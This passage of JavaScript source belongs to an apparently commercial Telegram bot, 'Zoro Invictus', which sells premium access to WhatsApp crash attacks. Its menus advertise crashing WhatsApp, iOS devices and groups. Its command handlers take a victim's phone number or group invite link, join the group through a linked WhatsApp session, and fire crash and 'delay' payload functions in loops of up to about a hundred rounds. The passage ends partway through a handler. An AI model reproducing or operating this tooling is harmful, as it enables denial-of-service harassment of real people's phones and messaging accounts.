          { text: "(◈) ᴛǫᴛᴏ", callback_data: "tqto" },
          { text: "(◈) ᴏᴡɴᴇʀ ᴍᴇɴᴜ", callback_data: "owner_menu" }
        ],
        [
          { text: "(⌭) sᴇᴛᴛɪɴɢs", callback_data: "setting" },
          { text: "(◈) ᴄʀᴇᴀᴛᴇᴘᴀɴᴇʟ", callback_data: "createpanel" }
        ],
          [
          { text: "(⩺) ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒", callback_data: "trashmenu" }
        ],
         [
          { text: "(⌭) ᴛᴏᴏʟs", callback_data: "tools1" }
        ],
        [
         { text: "(⌭) ᴀᴜᴛʜᴏʀ", url: "https://t.me/zoronotdev" }
        ]
      ]
    }
  });
await bot.sendAudio(
      chatId,
      fs.createReadStream('./image/kayzenn.mp3'),
      {
        caption: "Welcome To Bot Apps",
            parse_mode: "HTML",
            performer: "Zoro Invictus System",
            title: "System Booting Sound"
      }
    )
});

bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? `@${query.from.username}` : "Tidak ada username";
    const senderId = query.from.id;
    const runtime = getBotRuntime();
    const premiumStatus = getPremiumStatus(query.from.id);
    const randomImage = getRandomImage();
      
      await bot.answerCallbackQuery(query.id);

    let caption = "";
    let replyMarkup = {};

    if (query.data === "trashmenu") {
      caption = `
<blockquote> ━━━【𝗭𝗢𝗥𝗢】━━━
𝗭𝗢𝗥𝗢 𝗩.3 
╭▄︻デʍɛռʊ ɮʊɢ═══━一
┃    バグメニュー
━━━【𝗜𝗻𝘃𝗶𝘀𝗶𝗯𝗹𝗲】━━━
┃╰┈➤ /O-Iɴᴠɪs 62×͜×
┃ᝰ.ᐟ ᴘᴇɴʏᴇᴘᴏɴɢ ᴋᴜᴏᴛᴀ + ɪɴᴠsɪʙʟᴇ ʜᴀʀᴅ ᴅᴇʟᴀʏ
━━━【𝗩𝗶𝘀𝗶𝗯𝗹𝗲】━━━
┃╰┈➤ /O-Super 62×͜×
┃ᝰ.ᐟ ᴄʀᴀsʜ ᴜɪ/ʙʟᴀɴᴋ X Delay
┃╰┈➤ /O-Delay 62×͜×
┃ᝰ.ᐟ ᴅᴇʟᴀʏ - sᴛɪᴄᴋᴇʀ
┃╰┈➤ /O-Combo 62×͜×
┃ᝰ.ᐟ ᴍɪx - ᴘᴏᴡᴇʀ
┃╰┈➤ /O-Crash 62×͜×
┃ᝰ.ᐟ ᴄʀᴀsʜ ᴡʜᴀᴛsᴀᴘᴘ
┃╰┈➤ /O-Ios 62×͜×
┃ᝰ.ᐟ ᴊᴀɴᴅᴀ ᴘᴇɴɢɢᴏᴅᴀ ɪᴏs
━━━【𝗕𝘂𝗴 𝗚𝗿𝗼𝘂𝗽】━━━
┃╰┈➤ /O-Group (LinkGroup)
┃ᝰ.ᐟ ʙᴜɢ ɢʀᴏᴜᴘ
━━━【𝗧𝘆𝗽𝗲 𝗦𝗽𝗮𝗺】━━━
┃╰┈➤ /O-Clear 62×͜×
┃ᝰ.ᐟ 𝙐𝙣𝙩𝙪𝙠 𝘾𝙡𝙚𝙖𝙧 𝘽𝙪𝙜
╰━━━━━━━━━━━━━━━༉‧.
𝙊𝙉𝙀 𝘾𝙃𝘼𝙏 𝙊𝙉𝙀 𝘿𝙀𝘼𝙏𝙃 </blockquote>`;
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
    
    
    if (query.data === "setting") {
        await bot.editMessageMedia(
        {
          type: 'video',
          media: menusetting,
          caption: `<blockquote>╭━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━
┃ᝰ.ᐟ 所有者  : @zoronotdev
┃ᝰ.ᐟ バージョン : 3.0 
┃ᝰ.ᐟ ランタイム : ${runtime}
╰━━━━━━━━━━━━━━━━━━༉‧.
ᴢᴏʀᴏ ᴀʟᴡᴀʏs ғᴏʀ ʏᴏᴜ

╭━( ɪɴғᴏʀᴍᴀᴛɪᴏɴ ) 
┃ᝰ.ᐟ ユーザー : ${username}
┃ᝰ.ᐟ ユーザー : ${senderId}
┃ᝰ.ᐟ プレミアムステータス : ${premiumStatus}
╰━━━━━━━━━━━━━━━━━━༉‧.

╭━( 𝙾𝚆𝙽𝙴𝚁 𝙼𝙴𝙽𝚄 )
┃ᝰ.ᐟ /sᴇᴛᴊᴇᴅᴀ 
┃ᝰ.ᐟ /ᴀᴅᴅᴘʀᴇᴍ 
┃ᝰ.ᐟ /ᴅᴇʟᴘʀᴇᴍ 
┃ᝰ.ᐟ /ᴄᴇᴋᴘʀᴇᴍ
┃ᝰ.ᐟ /ᴀᴅᴅᴀᴅᴍɪɴ 
┃ᝰ.ᐟ /ʀᴇǫᴘᴀɪʀ 62×××
┃ᝰ.ᐟ /ᴇɴᴄᴊᴀᴠᴀ
┃ᝰ.ᐟ /ᴄᴇᴋɪᴅᴄʜ 
╰━━━━━━━━━━━━━━━━━━༉‧.</blockquote>`
        },
        {
          chat_id: chatId,
          message_id: messageId,
          reply_markup: {
            inline_keyboard: [
              [{ text: '🔙 Kembali', callback_data: 'back' }]
            ]
          }
        }
      )
    }

    

  
    

  
    if (query.data === "owner_menu") {
      caption = 
`<blockquote>╭━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━
┃ᝰ.ᐟ 所有者  : @zoronotdev
┃ᝰ.ᐟ バージョン : 3.0 
┃ᝰ.ᐟ ランタイム : ${runtime}
╰━━━━━━━━━━━━━━━━━━༉‧.
ᴢᴏʀᴏ ᴀʟᴡᴀʏs ғᴏʀ ʏᴏᴜ
╭━( ɪɴғᴏʀᴍᴀᴛɪᴏɴ )
┃ᝰ.ᐟ ユーザー : ${username}
┃ᝰ.ᐟ ユーザー : ${senderId}
┃ᝰ.ᐟ プレミアムステータス : ${premiumStatus}
╰━━━━━━━━━━━━━━━━━━༉‧.
オタックス・ダーリング・スイング
╭━( 𝚘𝚠𝚗𝚎𝚛 𝙼𝙴𝙽𝚄 )
┃ᝰ.ᐟ /ᴀᴅᴅᴀᴅᴍɪɴ 
┃ᝰ.ᐟ ᴅᴇʟᴀᴀᴅᴅᴀᴅᴅᴍɪɴ
┃ᝰ.ᐟ addprem
┃ᝰ.ᐟ /ᴅᴇʟᴘʀᴇᴍ 
╰━━━━━━━━━━━━━━━━━━༉‧.</blockquote>`;

      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }

  
  if (query.data === "tqto") {
      caption = `
<blockquote>(⸙)(⸙) ᴛᴇʀɪᴍᴀ ᴋᴀsɪʜ ʙᴜᴀᴛ sᴇᴍᴜᴀ ʙᴜʏᴇʀ sᴄʀɪᴘᴛ ᴅᴀɴ ᴍʏ ᴘᴀʀᴛɴᴇʀ ᴀɴᴅ ᴍʏ ᴏᴡɴᴇʀ ɴᴀᴍᴀ ᴛᴇʟᴀʜ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ sᴄʀɪᴘᴛ ᴢᴇɴᴢᴏ ᴛᴏʟᴏɴɢ ᴊᴀɴɢᴀɴ ᴅɪɢᴜɴᴀᴋᴀɴ ᴜɴᴛᴜᴋ ʜᴀʟ ᴛɪᴅᴀᴋ ʙᴀɪᴋ ᴀᴛᴀᴜ ᴍᴇɴʏᴇʀᴀɴɢ ᴏʀᴀɴɢ ʏᴀɴɢ ᴛɪᴅᴀᴋ ʙᴇʀsᴀʟᴀʜ ᴛᴇʀɪᴍᴀ ᴋᴀsɪʜ
 ╭━( 𝗧𝗵𝗮𝗻𝗸𝘀 𝗧𝗼 )
 ᝰ.ᐟ ᴀʟʟᴀʜ [ ᴍʏ ɢᴏᴅ ]
 ᝰ.ᐟ ʙᴜɴᴅᴀʜᴀʀᴀ [ ᴇᴍᴀᴋ ɢᴡ ]
 ᝰ.ᐟ sᴀɴᴢᴏᴘᴇ [ ɢᴀɴᴛᴇɴɢ & ᴀᴜᴛʜᴏʀ]
 ᝰ.ᐟ ᴍʙᴀᴘᴇ [ sᴀɴɢᴇᴀɴ ]
 ᝰ.ᐟ ᴀʟʟ ᴍʏ ᴘᴀʀᴛɴᴇʀ
 ᝰ.ᐟ ғᴏʀ ᴀʟʟ ʙᴜʏʏᴇʀ sᴄʀɪᴘᴛ
⋆━━━━━━━━━━━༉‧.</blockquote>
`;
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
  
  
    if (query.data === "createpanel") {
      caption = `<blockquote>
╭━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━
┃ᝰ.ᐟ 所有者  : @zoronotdev
┃ᝰ.ᐟ バージョン : 3.0 Pro Gen 1
┃ᝰ.ᐟ ランタイム : ${runtime}
╰━━━━━━━━━━━━━━━━━━༉‧.
ᴢᴏʀᴏ ᴀʟᴡᴀʏs ғᴏʀ ʏᴏᴜ
╭━( ɪɴғᴏʀᴍᴀᴛɪᴏɴ )
┃ᝰ.ᐟ ユーザー : ${username}
┃ᝰ.ᐟ ユーザーID : ${senderId}
┃ᝰ.ᐟ プレミアムステータス : ${premiumStatus}
╰━━━━━━━━━━━━━━━━━━༉‧.
オタックス・ダーリング・スイング
╭━( ᴄʀᴇᴀᴛᴇ ᴘᴀɴᴇʟ )
┃ᝰ.ᐟ /1ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /2ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /3ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /4ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /5ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /6ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /7ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /8ɢʙ ᴜsᴇʀ, ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /9ɢʙ ᴜsᴇʀ,ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /10ɢʙ ᴜsᴇʀ,ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /11ɢʙ ᴜsᴇʀ,ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /ᴜɴʟɪ ᴜsᴇʀ,ɪᴅ ᴛᴇʟʟᴇ
┃ᝰ.ᐟ /ᴄʀᴇᴀᴛᴇᴀᴅᴍɪɴ ᴜsᴇʀ,ɪᴅ ᴛᴇʟᴇ
┃ᝰ.ᐟ /ᴅᴇʟsrv
┃ᝰ.ᐟ /ʟɪsᴛsrv
╰━━━━━━━━━━━━━━━━━━༉‧.</blockquote>
`;
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
  
    if (query.data === "ZORO") {
      caption = `\`\`\`
━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━

𝘽𝙖𝙜𝙞 𝙆𝙖𝙡𝙞𝙖𝙣 𝙮𝙖𝙣𝙜 𝙡𝙞𝙢𝙞𝙩 𝙗𝙞𝙨𝙖 𝙢𝙚𝙣𝙜𝙚𝙩𝙞𝙠
/ZORO (menggunakan garis miring ya).
𝙣𝙖𝙣𝙩𝙞 𝙤𝙩𝙖 𝙖𝙠𝙖𝙣 𝙢𝙚𝙣𝙜𝙞𝙧𝙞𝙢𝙠𝙖𝙣 𝙥𝙚𝙨𝙖𝙣 𝙠𝙚𝙥𝙖𝙙𝙖 𝙠𝙖𝙡𝙞𝙖𝙣.😁
𝙙𝙞𝙩𝙪𝙣𝙜𝙜𝙪 𝙮𝙖!

╭━( sᴏʟᴜsɪ ʟɪᴍɪᴛ )
┃ᝰ.ᐟ /zoro
┃ᴍᴇɴɢɪʀɪᴍ ᴘᴇsᴀɴ ᴋᴇ ᴢᴏʀᴏ 
╰━━━━━━━━━━━━━━━━━━༉‧.

╭━( ᴘᴀʏᴍᴇɴᴛ ᴏᴡɴᴇʀ )
┃ᝰ.ᐟ /qris
┃ᝰ.ᐟ /dana
┃ᝰ.ᐟ /ovo
┃ᝰ.ᐟ /gopay
╰━━━━━━━━━━━━━━━━━━༉‧.
𝙏𝙚𝙧𝙞𝙢𝙖𝙠𝙖𝙨𝙞𝙝 𝙩𝙚𝙡𝙖𝙝 𝙢𝙚𝙢𝙗𝙚𝙡𝙞 𝙨𝙘𝙧𝙞𝙥𝙩 𝙞𝙣𝙞!
𝙟𝙞𝙠𝙖 𝙖𝙙𝙖 𝙠𝙪𝙧𝙖𝙣𝙜𝙣𝙮𝙖 𝙗𝙞𝙨𝙖 𝙡𝙖𝙥𝙤𝙧 𝙠𝙚 𝙯𝙤𝙧𝙤!
𝙨𝙚𝙝𝙖𝙩 𝙨𝙚𝙝𝙖𝙩 𝙤𝙧𝙖𝙣𝙜 𝙗𝙖𝙞𝙠🥳
\`\`\``;
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
  
     if (query.data === "installmenu") {
      caption = `
<blockquote>╭━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━
┃ᝰ.ᐟ 所有者  : @zoronotdev
┃ᝰ.ᐟ バージョン : 3.0 Pro Gen 1
┃ᝰ.ᐟ ランタイム : ${runtime}
╰━━━━━━━━━━━━━━━━━━༉‧.
ᴢᴏʀᴏ ᴀʟᴡᴀʏs ғᴏʀ ʏᴏᴜ
╭━( ɪɴғᴏʀᴍᴀᴛɪᴏɴ )
┃ᝰ.ᐟ ユーザー : ${username}
┃ᝰ.ᐟ ユーザーID : ${senderId}
┃ᝰ.ᐟ プレミアムステータス : ${premiumStatus}
╰━━━━━━━━━━━━━━━━━━༉‧.
オタックス・ダーリング・スイング
╭━( ɪɴsᴛᴀʟʟ ᴍᴇɴᴜ )
┃ᝰ.ᐟ /ɪɴsᴛᴀʟʟᴘᴀɴᴇʟ
┃ᝰ.ᐟ /ᴜɴɪɴsᴛᴀʟʟᴘᴀɴᴇʟ
┃ᝰ.ᐟ /ʜᴀᴄᴋʙᴀᴄᴋ
┃ᝰ.ᐟ /ɪɴsᴛᴀʟʟᴅᴇᴘᴇɴᴅ
┃ᝰ.ᐟ /sᴛᴇʟʟᴀʀ
┃ᝰ.ᐟ /ᴇʟʏsɪᴜᴍ
┃ᝰ.ᐟ /ɪɴsᴛᴀʟʟᴘᴀɴᴇʟ2
╰━━━━━━━━━━━━━━━━━━༉‧.</blockquote>
`;
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
    if (query.data === "tools1") {

      caption = `
<blockquote><b>╭━━━【𝗭𝗢𝗥𝗢 𝗜𝗡𝗩𝗜𝗖𝗧𝗨𝗦】━━━</b>
<b>┃ᝰ.ᐟ 所有者  : @zoronotdev</b>
<b>┃ᝰ.ᐟ バージョン : 3.0 </b>
<b>┃ᝰ.ᐟ ランタイム : ${runtime}</b>
<b>╰━━━━━━━━━━━━━━━━━━༉‧.</b>

<b>ᴢᴏʀᴏ ᴀʟᴡᴀʏs ғᴏʀ ʏᴏᴜ</b>

<b>╭━( ɪɴғᴏʀᴍᴀᴛɪᴏɴ )</b>
<b>┃ᝰ.ᐟ ユーザー : ${username}</b>
<b>┃ᝰ.ᐟ ユーザー : ${senderId}</b>
<b>┃ᝰ.ᐟ プレミアムステータス : ${premiumStatus}</b>
<b>╰━━━━━━━━━━━━━━━━━━༉‧.</b>

<b>オタックス・ダーリング・スイング</b>

<b>╭━( ᴛᴏᴏʟs ᴍᴇɴᴜ ᴀᴡ )</b>
<b>┃ᝰ.ᐟ /play</b>
<b>┃ᝰ.ᐟ /ytsmp3</b>
<b>┃ᝰ.ᐟ /ytsmp4</b>
<b>┃ᝰ.ᐟ /tiktoksearch</b>
<b>╰━━━━━━━━━━━━━━━━━━༉‧.</b></blockquote>`,

      replyMarkup = {
        inline_keyboard: [
       [{ text: "🔙 BACK", callback_data: "back_to_main" }]        
      ]
    }
  };
        if (query.data === "back_to_main") {
      caption =`<blockquote>(⸙) ɦเ เɱ ȥσɾσ ιɳʋιƈƚυʂ
(⸙𝚉𝚘𝚛𝚘 𝙸𝚗𝚟𝚒𝚌𝚝𝚞𝚜) ʜᴀʟᴏ ɢᴀʏs, ${username}.</blockquote>
ᴛᴇʀɪᴍᴀᴋᴀsɪʜ ᴛᴇʟᴀʜ sᴇᴛɪᴀ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ᴢᴏʀᴏ ɪɴᴠɪᴄᴛᴜs.
sᴇʟᴀʟᴜ ɴᴀɴᴛɪᴋᴀɴ, ɪɴғᴏ, ᴘʀᴏᴊᴇᴄᴛ ᴛᴇʀʙᴀʀᴜ ᴅᴀʀɪ ᴋᴀᴍɪ⎙
⸙ sʏsᴛᴇᴍ ɪɴғᴏ ⸙
• ᴀᴜᴛʜᴏʀ : @zoronotdev
• ᴠᴇʀsɪ : ᴠ.3
<blockquote> ⎈ ᴛʜᴀɴᴋs ⎈ </blockquote>`,
    
    replyMarkup= {
      inline_keyboard: [
        [
          { text: "(◈) ᴛǫᴛᴏ", callback_data: "tqto" },
          { text: "(◈) ᴏᴡɴᴇʀ ᴍᴇɴᴜ", callback_data: "owner_menu" }
        ],
        [
          { text: "(⌭) sᴇᴛᴛɪɴɢs", callback_data: "setting" },
          { text: "(◈) ᴄʀᴇᴀᴛᴇᴘᴀɴᴇʟ", callback_data: "createpanel" }
        ],
          [
          { text: "(⩺) ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒", callback_data: "trashmenu" }
        ],
         [
          { text: "(⌭) ᴛᴏᴏʟs", callback_data: "tools1" }
        ],
        [
         { text: "(⌭) ᴀᴜᴛʜᴏʀ", url: "https://t.me/sanzope" }
        ]
      ]
    }
  };


    await bot.editMessageMedia(
      {
        type: "video",
        media: randomPick(menuVideos),
        caption: caption,
        parse_mode: "HTML"
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup
      }
    );

    await bot.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Error handling callback query:", error);
  }
}),

//=======CASE BUG=========//

bot.onText(/\/O-Ios (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const Jid = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const userId = msg.from.id;
  const cooldown = checkCooldown(userId);
  const target = Jid;
  
   
if (shouldIgnoreMessage(msg)) return;
 

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }


if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, randomImage, {
    caption: `\`\`\`KAMU TIDAK MEMILIKI AKSES\`\`\`
( ! ) Silahkan AddPremium Sebelum Menggunakan Bug
`,
    parse_mode: "MarkdownV2",
    reply_markup: {
      inline_keyboard: [
        [{ text: "𝘖𝘸𝘯𝘦𝘳", url: "https://t.me/ZORONOTDEV" }]
      ]
    }
  });
}

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "🙈 Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /reqpair 62xxx"
      );
    }
    
      if (cooldown > 0) {
  return bot.sendMessage(chatId, 
`Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }
  

    const sentMessage = await bot.sendVideo(chatId, "https://files.catbox.moe/7b3isp.mp4", {
      caption: `
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${formattedNumber}
- 状態 : 🤤sᴀʙᴀʀ ʙᴏsᴋᴜ....ᴢᴏʀᴏ
\`\`\`
`, parse_mode: "MarkdownV2"
    });
    
   
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
  for (let i = 0; i <= 100; i++) {   
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await ZORONakal;
      await ZOROiPhone(target);
      await sleep(1000);
      }
  
  
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    
 await bot.editMessageCaption(`
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${formattedNumber}
- 状態 : 𝙎𝙪𝙙𝙖𝙝 𝘽𝙚𝙧𝙝𝙖𝙨𝙞𝙡 𝘽𝙤𝙨𝙠𝙪....
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "MarkdownV2",
      reply_markup: {
        inline_keyboard: [[{ text: "𝚂𝚄𝙲𝙲𝙴𝚂𝚂", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `🙈 Gagal mengirim bug: ${error.message}`);
  }
});   

bot.onText(/\/O-Group(?:\s+(.+))?/, async (msg, match) => {
  const senderId = msg.from.id;
  const chatId = msg.chat.id;
  const randomImage = getRandomImage();
  const userId = msg.from.id;
  const cooldown = checkCooldown(userId);

if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "🙈 Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /reqpair 62xxx"
      );
    }

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, randomImage, {
    caption: `\`\`\`KAMU TIDAK MEMILIKI AKSES\`\`\`
( ! ) Silahkan AddPremium Sebelum Menggunakan Bug
`,
    parse_mode: "MarkdownV2",
    reply_markup: {
      inline_keyboard: [
        [{ text: "𝘖𝘸𝘯𝘦𝘳", url: "https://t.me/ZORONOTDEV" }]
      ]
    }
  });
}
    if (cooldown > 0) {
  return bot.sendMessage(chatId, 
`Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }


  const groupLink = match[1]?.trim();
  if (!groupLink) {
    return bot.sendMessage(
      chatId,
      "🚫 Masukin link grup yang bener!\nContoh: /O-Group https://chat.whatsapp.com/xxxx"
    );
  }

  if (!/^https:\/\/chat\.whatsapp\.com\/[A-Za-z0-9]+$/.test(groupLink)) {
    return bot.sendMessage(
      chatId,
      "🚫 Link grup salah!\nContoh: /O-Group https://chat.whatsapp.com/xxxx"
    );
  }

  const groupCode = groupLink.split("https://chat.whatsapp.com/")[1];

  try {
    await bot.sendMessage(chatId, "⏳ Sedang join grup, tunggu bentar..."); 
    
    const groupJid = await sock.groupAcceptInvite(groupCode);
    await bot.sendMessage(
      chatId,
      "✅ Berhasil join grup! Kirim bug sekarang..."
    );
    const target = groupJid;
    const sentMessage = await bot.sendVideo(chatId, "https://files.catbox.moe/7b3isp.mp4", {
      caption: `
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${groupJid}
- 状態 : 🤤sᴀʙᴀʀ ʙᴏsᴋᴜ....ᴢᴏʀᴏ
\`\`\`
`, parse_mode: "MarkdownV2"
    });
    
   
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
  for (let i = 0; i <= 8; i++) {   
    await fuckgroup(target);
    await FreezePackk(target);
    await UiLocation(target, Ptcp = true);
      }
    await bot.editMessageCaption(`
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${groupJid}
- 状態 : 𝙎𝙪𝙙𝙖𝙝 𝘽𝙚𝙧𝙝𝙖𝙨𝙞𝙡 𝘽𝙤𝙨𝙠𝙪....
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "MarkdownV2",
      reply_markup: {
        inline_keyboard: [[{ text: "𝚂𝚄𝙲𝙲𝙴𝚂𝚂", url: `${groupJid}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `🙈 Gagal mengirim bug: ${error.message}`);
  }
});

bot.onText(/\/O-Delay (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const Jid = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const userId = msg.from.id;
  const cooldown = checkCooldown(userId);
  const target = Jid;
  const mention = Jid;
  
   
if (shouldIgnoreMessage(msg)) return;
 

  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }


if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, randomImage, {
    caption: `\`\`\`KAMU TIDAK MEMILIKI AKSES\`\`\`
( ! ) Silahkan AddPremium Sebelum Menggunakan Bug
`,
    parse_mode: "MarkdownV2",
    reply_markup: {
      inline_keyboard: [
        [{ text: "𝘖𝘸𝘯𝘦𝘳", url: "https://t.me/ZORONOTDEV" }]
      ]
    }
  });
}

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "🙈 Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /reqpair 62xxx"
      );
    }
    
      if (cooldown > 0) {
  return bot.sendMessage(chatId, 
`Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }
  

    const sentMessage = await bot.sendVideo(chatId, "https://files.catbox.moe/xjqtaq.mp4", {
      caption: `
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${formattedNumber}
- 状態 : 🤤sᴀʙᴀʀ ʙᴏsᴋᴜ....ᴢᴏʀᴏ
\`\`\`
`, parse_mode: "MarkdownV2"
    });
    
   
    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
  for (let i = 0; i <= 100; i++) {   
      await OtaDelay(target);
      await OtaDelay(target);
      await Location(target);
      await Location(target);
      await Location(target);
      await ProtoX(target, mention);
      await ZOROxxdelay(target, mention);
      await ZOROxxdelay(target, mention);
      await ZOROxxdelay(target, mention);
      await ZOROxxdelay(target, mention);
      await OtaSuperDelay(sock, target, mention);
      await OtaSuperDelay(sock, target, mention);
      await OtaSuperDelay(sock, target, mention);
      await OtaSuperDelay(sock, target, mention);
      await ZOROSticker(target);
      await ZOROSticker(target);
      await sleep(1000);
      }
  
  
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");
    
    
 await bot.editMessageCaption(`
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${formattedNumber}
- 状態 : 𝙎𝙪𝙙𝙖𝙝 𝘽𝙚𝙧𝙝𝙖𝙨𝙞𝙡 𝘽𝙤𝙨𝙠𝙪....
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "MarkdownV2",
      reply_markup: {
        inline_keyboard: [[{ text: "𝚂𝚄𝙲𝙲𝙴𝚂𝚂", url: `https://wa.me/${formattedNumber}` }]]
      }
    });

  } catch (error) {
    bot.sendMessage(chatId, `🙈 Gagal mengirim bug: ${error.message}`);
  }
});   

bot.onText(/\/O-Invis (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const Jid = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const userId = msg.from.id;
  const cooldown = checkCooldown(userId);
  const mention = Jid;
  const isTarget = Jid;
  const target = Jid;

if (shouldIgnoreMessage(msg)) return;
 
  if (cooldown > 0) {
  return bot.sendMessage(chatId, `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }

if (!premiumUsers.some(user => user.id === senderId && new Date(user.expiresAt) > new Date())) {
  return bot.sendPhoto(chatId, randomImage, {
    caption: `\`\`\`KAMU TIDAK MEMILIKI AKSES\`\`\`
( ! ) Silahkan AddPremium Sebelum Menggunakan Bug
`,
    parse_mode: "MarkdownV2",
    reply_markup: {
      inline_keyboard: [
        [{ text: "𝘖𝘸𝘯𝘦𝘳", url: "https://t.me/ZORONOTDEV" }]
      ]
    }
  });
}

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "🙈 Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /reqpair 62xxx"
      );
    }
    
      if (cooldown > 0) {
  return bot.sendMessage(chatId, 
`Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`);
  }
  

    const sentMessage = await bot.sendVideo(chatId, "https://files.catbox.moe/xjqtaq.mp4", {
      caption: `
\`\`\`
# ᴢᴏʀᴏ ᴀᴛᴛᴀᴄᴋ一緒
- ターゲット : ${formattedNumber}
